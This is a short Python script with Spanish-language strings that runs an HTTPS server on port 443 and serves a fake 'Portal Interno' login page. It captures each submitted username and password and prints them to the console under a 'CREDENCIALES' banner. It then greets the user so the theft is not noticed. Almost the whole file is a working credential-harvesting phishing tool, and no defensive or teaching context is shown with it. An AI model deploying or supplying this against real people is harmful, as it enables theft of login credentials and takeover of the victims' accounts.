from http.server import BaseHTTPRequestHandler, HTTPServer
import urllib.parse, ssl

FORM = b"""<!doctype html><html><head><meta charset='utf-8'><title>Portal Interno</title></head>
<body style='font-family:sans-serif;max-width:420px;margin:3em auto'>
<h2>Portal Interno - Iniciar sesion (HTTPS)</h2>
<form method='POST' action='/login'>
<p>Usuario: <input name='username'></p>
<p>Clave: <input name='password' type='password'></p>
<button>Entrar</button>
</form></body></html>"""

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header('Content-Type', 'text/html; charset=utf-8')
        self.end_headers()
        self.wfile.write(FORM)
    def do_POST(self):
        n = int(self.headers.get('Content-Length', 0))
        body = self.rfile.read(n).decode('utf-8', 'replace')
        d = urllib.parse.parse_qs(body)
        u = d.get('username', [''])[0]
        p = d.get('password', [''])[0]
        print(f"\n[*] CREDENCIALES (HTTPS) -> usuario={u} | clave={p}\n")
        self.send_response(200)
        self.send_header('Content-Type', 'text/html; charset=utf-8')
        self.end_headers()
        self.wfile.write(f"<h3>Bienvenido {u}</h3>".encode())

httpd = HTTPServer(('0.0.0.0', 443), H)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(certfile='cert.pem', keyfile='key.pem')
httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
print("[*] Servidor HTTPS escuchando en el puerto 443 ...")
httpd.serve_forever()